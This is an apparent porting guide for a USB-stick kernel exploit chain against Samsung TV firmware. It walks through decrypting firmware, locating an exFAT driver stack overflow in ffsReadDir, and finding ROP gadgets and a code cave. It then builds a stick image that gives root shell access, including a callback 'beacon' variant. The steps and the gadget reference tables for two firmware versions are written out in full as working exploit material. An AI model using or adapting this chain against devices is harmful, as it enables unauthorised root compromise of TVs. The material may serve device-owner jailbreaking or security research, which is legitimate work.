# PORTING — bring the chain to another Samsung TV

Goal: determine the ten chain constants for a new Samsung TV firmware, adapt the
trigger frame, and build a stick image. Follow the order — every step has a
**pass criterion**; if it fails, do not continue.

For *where to get* the inputs (firmware, keys, tools), see
[`ACQUISITION.md`](ACQUISITION.md).

## 0. Tooling

Two images cover everything:

```sh
# 1) builder + analysis toolchain (python3, binutils-arm, unzip, mtools, exfatprogs, qemu-user)
docker build -t sammysayssudo/builder:1 docker/

# 2) Rust tools: decryption (unixtract) and VDFS4 (vdfs-unpack)
git clone --depth 1 https://github.com/theubusu/unixtract
git clone --depth 1 https://github.com/gtors/vdfs-unpack
docker run --rm -v "$PWD/unixtract":/src -v "$PWD/vdfs-unpack":/dst -w /src \
  rust:1-slim bash -c 'apt-get update -qq && apt-get install -y -qq build-essential \
    && cargo build --release && cd /dst && cargo build --release'
```

Analysis runs in the builder image (it ships `binutils-arm-none-eabi`, `unzip`
and `python3`):

```sh
docker run --rm -v /tmp:/t -w /t sammysayssudo/builder:1 \
  arm-linux-gnueabi-objdump -d --start-address=0x2bb4 --stop-address=0x31e8 /t/core.ko
```

`./build-stick.sh` builds the image on first use if it is missing.

## 1. Obtain the firmware

The Samsung model page (`samsung.com/<region>/support/model/<MODEL>/`) lists an
"Upgrade File (USB type)" ZIP named `T-XXXYYY.zip` (e.g. `T-MSMDEUC.zip`,
`T-NKMDEUC.zip`).

Inside: `T-XXX/image/info.txt` + `upgrade.msd`.

**Pass criterion:** `info.txt` reports `model string`, `build date`,
`used key type` (e.g. "MuseM Rel key") and `partitions`.

## 2. Decrypt

```sh
# let unixtract try its MSD11 key set
docker exec ogrust /src/target/release/unixtract /t/fw/upgrade.msd /t/out
```

**Pass criterion:** 8–9 sections extracted, including `uImage` and
`platform.img`. If it fails: the key is missing — search `src/keys.ukf` for
your platform tag (`MSD10/11`, `NKL/NKM`, `PTM*`, `KSU2EC`, …).

For MuseM images (2019) the included `scripts/msd_extract.py` works as well
(MSDU11, AES-128, fixed key).

## 3. Unpack the root filesystem

```sh
docker exec ogvdfs /src/target/release/vdfs-unpack /t/out/platform.img /t/rootfs
```

**Pass criterion:** `/root/usr/lib/modules/<kernel>/kernel/exfat_core.ko` and
`exfat_fs.ko` exist.

> Known upstream bug: duplicate directory entries abort the run with `EEXIST`.
> Fix: tolerate `AlreadyExists` in `create_dir_all` (see the patch note in
> `builder/lab/README.md`).

## 4. Check the modules (this is where it is decided)

```sh
sha256sum rootfs/root/usr/lib/modules/*/kernel/exfat_*.ko
strings exfat_core.ko | grep -E "1\.1\.11p1"
python3 - <<'EOF'
import re
d=open('exfat_core.ko','rb').read()
print(re.search(rb'vermagic=([^\x00]+)', d).group(1))
print('ffsReadDir' in d.decode('latin1'))
EOF
```

**Pass criterion:** driver version `1.1.11p1` and the `ffsReadDir` symbol
present. Compare with `profiles/`: identical hashes means the profile fits and
no port is needed (just build the image).

## 5. Analyze the kernel

```sh
python3 - <<'EOF'
import struct
d=open('/t/out/uImage','rb').read()
magic,hcrc,t,size,load,ep,dcrc,os_,arch,typ,comp,name=struct.unpack('>IIIIIIIBBBB32s', d[:64])
print(name.rstrip(b'\0'), hex(load), size)
open('/tmp/kernel.bin','wb').write(d[64:64+size])
EOF
python3 scripts/verify_tsm_profile.py /t/out        # checks symbols/gadgets
```

Or individually through `__ksymtab`:

```sh
python3 builder/tools/ksymtab_scan.py /tmp/kernel.bin 0xC0008000 \
  call_usermodehelper memcpy v7_coherent_kern_range \
  schedule_timeout_uninterruptible SfdUepVerifyFileSignature
```

**Pass criterion:** all five symbols resolve to plausible addresses (`0xC0…`).

## 6. Find a cave

A zero run in `.text` (addressable, executable, unused):

```sh
python3 - <<'EOF'
d=open('/tmp/kernel.bin','rb').read(); base=0xC0008000
runs=[];i=0;n=len(d[:0x200000])
while i<n:
    if d[i]==0:
        j=i
        while j<n and d[j]==0: j+=1
        if j-i>=0x600: runs.append((base+i,j-i))
        i=j
    else: i+=1
print([(hex(a),hex(l)) for a,l in runs[:5]])
EOF
```

**Pass criterion:** a run ≥ 0x600 bytes at a fixed, plausible address
(T-MSM/NikeL: `0xC0008358`, 3240 bytes).

## 7. Find the gadgets

| Constant | Pattern / source |
|---|---|
| `ldm_ip` | `ldm ip,{r2,r3,r4,r7-r10,sp,lr,pc}` = word `0xE89CE79C` |
| `copy_window` | bytes `04 20 a0 e1 0c 10 a0 e1 06 00 a0 e1 33 ff 2f e1` (`mov r2,r4; mov r1,ip; mov r0,r6; blx r3`) |
| `save_r1` | bytes `f0 21 c4 e1 18 10 84 e5` (`strd r2,[r4]; str r1,[r4,#0x18]`) |
| `flush_wrapper` | right before a `BL` to `coherent`: `add r1,r4,#0x1c; mov r0,r4` |
| `coherent` | `v7_coherent_kern_range` from `__ksymtab` |

```sh
python3 - <<'EOF'
d=open('/tmp/kernel.bin','rb').read(); base=0xC0008000
for name,pat in (("ldm",bytes.fromhex("9ce79ce8")),
                 ("copy_window",bytes.fromhex("0420a0e10c10a0e10600a0e133ff2fe1")),
                 ("save_r1",bytes.fromhex("f021c4e1181084e5"))):
    i=d.find(pat); print(name, hex(base+i) if i>=0 else "MISSING")
EOF
```

## 8. Driver frame geometry (the hard part)

The overflow lands relative to the **name buffer** on `ffsReadDir`'s stack.
You need the offsets where the saved registers sit (T-MSM/NikeL: `+520`
r6/r4, `+552` sp, `+556` pc — these become the trigger's `--put` values).

Procedure:

1. Locate `ffsReadDir` in the module (`readelf -s exfat_core.ko | grep ffsReadDir`).
2. Inspect the prologue: `push {…}` + `sub sp, #N` → frame size.
3. Find the copy loop: `memcpy`/`str` with an `sp`-relative destination; derive
   the distance from buffer start to saved registers.
4. Check against the trigger: pick `--num-ext` so the copy reaches exactly `pc`;
   set the `--put` offsets accordingly.

**Pass criterion:** in the QEMU lab (`builder/lab/`) `num_ext = N` crashes with
a controllable `pc`, while `N-1` stays clean.

## 9. Add the profile and build

1. New profile in `builder/tools/build_kernel_stage.py` (`umh`, `park`, `uep`,
   `coherent`, `path`, `command`).
2. New profile in `builder/tools/build_cave_blob.py` (`ldm_ip`, `copy_window`,
   `memcpy`, `save_r1`, `flush_wrapper`, `coherent`).
3. In `builder/tools/mk_usb_stick.py`: `choices`, `cave_profile` mapping,
   `constants` entry (`ldm`).
4. Create `profiles/<name>.json` (addresses, module hashes, status).
5. `./build-stick.sh <profile>` and verify the constants inside the image.

## 10. Test

1. **Hot-plug** first (no reboot needed): plug in, `nc -z <TV-IP> 22`.
2. If port 22 stays closed: build the **beacon** variant
   (`--beacon <PC-IP>:4444`), run `nc -l 4444`, plug in.
3. Only then test a cold boot with the stick inserted.
4. Pull the stick after success (root persists for the running session).

**Abort:** reboot loop → pull the stick, check the firmware version, re-verify
the profile against the real image. No blind retries.

## Reference values

| Constant | T-MSM (4.1.10) | NikeL (4.1.10) |
|---|---|---|
| `ldm_ip` | `0xC053107C` | `0xC05455BC` |
| `copy_window` | `0xC010A158` | `0xC010F424` |
| `memcpy` | `0xC02014C0` | `0xC020B120` |
| `save_r1` | `0xC04A4E5C` | `0xC04B35CC` |
| `flush_wrapper` | `0xC0012B94` | `0xC00128EC` |
| `coherent` | `0xC001CEE8` | `0xC001D808` |
| `umh` | `0xC003A2E4` | `0xC003B87C` |
| `park` | `0xC051EDCC` | `0xC05330E0` |
| `uep` | `0xC01D49B8` | `0xC01DE028` |
| cave | `0xC0008358..0xC0009000` | same |
